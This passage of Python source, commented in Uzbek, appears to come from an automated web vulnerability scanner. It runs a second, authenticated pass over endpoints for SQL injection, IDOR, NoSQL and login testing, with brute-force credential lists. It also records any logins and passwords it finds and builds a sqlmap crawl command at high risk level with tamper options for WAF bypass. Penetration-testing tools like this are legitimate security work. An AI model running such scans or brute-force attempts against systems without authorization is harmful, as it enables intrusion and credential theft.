            return (e.get("type"), e.get("path"), e.get("param"), e.get("where"))

        if explicit_eps:
            # aniq berilgan endpointlar (foydalanuvchi so'ragan) + yangi ochilganlar
            seen_paths = {_sig(e) for e in endpoints}
            auth_eps = list(endpoints) + [e for e in auth_eps if _sig(e) not in seen_paths]
        else:
            # 2-bosqichda sessiya bilan qayta tekshirish:
            # - auth/nosqli endpointlar o'tkazib yuboriladi (1-bosqichda bajarilgan)
            # - sqli/idor endpointlar QAYTA tekshiriladi (sessiya bilan yangi natija berishi mumkin)
            pass1_sigs = {_sig(e) for e in endpoints}
            # 1-bosqichdagi sqli endpointlarni 2-bosqichga ham qo'shish (sessiya bilan qayta sinash)
            pass1_sqli_eps = [e for e in endpoints if e.get("type") == "sqli"]
            skipped = 0
            new_eps = []
            for e in auth_eps:
                if _sig(e) in pass1_sigs and e.get("type") in ("auth", "nosqli"):
                    skipped += 1
                else:
                    new_eps.append(e)
            # 1-bosqichdagi sqli endpointlarni sessiya bilan qayta tekshirish uchun qo'shish
            new_sigs = {_sig(e) for e in new_eps}
            for e in pass1_sqli_eps:
                if _sig(e) not in new_sigs:
                    new_eps.append(e)
            auth_eps = new_eps
            if progress and skipped:
                progress(f"2-bosqich: {skipped} ta auth/nosqli endpoint o'tkazib yuborildi "
                         f"— {len(auth_eps)} ta (yangi + qayta sqli) tekshiriladi")
        before = len(res.findings)
        seen = _run_endpoints(tgt, auth_eps, model, classes, res, threshold, progress, on_finding,
                              verify, use_sqlmap, brute, max_attempts, credlist, userlist, passlist, seen)
        pass2_count = len(res.findings) - before
        # login ortida topilgan yangi topilmalarni belgilaymiz
        for f in res.findings[before:]:
            f.details["bosqich"] = "autentifikatsiyadan keyin (login ortida)"
    elif auth_src:
        res.log.append("2-bosqich: login muvaffaqiyatsiz — autentifikatsiyali crawl o'tkazilmadi")

    res.stats = {"endpointlar": len(endpoints), "chegara": threshold,
                 "1-bosqich topilmalar": pass1_count,
                 "autentifikatsiya": (auth_src[0] if auth_src else "yo'q"),
                 "2-bosqich (login ortida) topilmalar": pass2_count}
    # Ikki bosqichda bir xil topilma takrorlanishi mumkin — dublikatlarni olib tashlaymiz
    uniq, seen_sig = [], set()
    for f in res.findings:
        sig = (f.vuln_type, (f.location or "").split(" ")[0],
               f.details.get("topilgan login"), f.details.get("topilgan parol"))
        if sig in seen_sig:
            continue
        seen_sig.add(sig)
        uniq.append(f)
    res.findings = uniq
    # Chuqur mustaqil tekshirish uchun butun-sayt sqlmap buyrug'i
    if any(e.get("type") == "sqli" for e in endpoints):
        res.stats["sqlmap_crawl_buyrug'i"] = sqlmap_crawl_cmd(base_url)
        # WAF biror topilmada aniqlangan bo'lsa — tamper bilan butun-sayt crawl buyrug'i
        waf_f = next((f for f in res.findings
                      if f.vuln_type == "sqli" and (f.details or {}).get("tavsiya etilgan tamperlar")), None)
        if waf_f:
            import shlex as _sh
            tstr = waf_f.details["tavsiya etilgan tamperlar"].replace(" ", "")
            res.stats["sqlmap_crawl (WAF bypass, tamper)"] = (
                f"sqlmap -u {_sh.quote(base_url)} --crawl=2 --forms --batch --level=5 --risk=3 "
                f"--random-agent --tamper={_sh.quote(tstr)} --delay=1")
    res.finish()
    return res
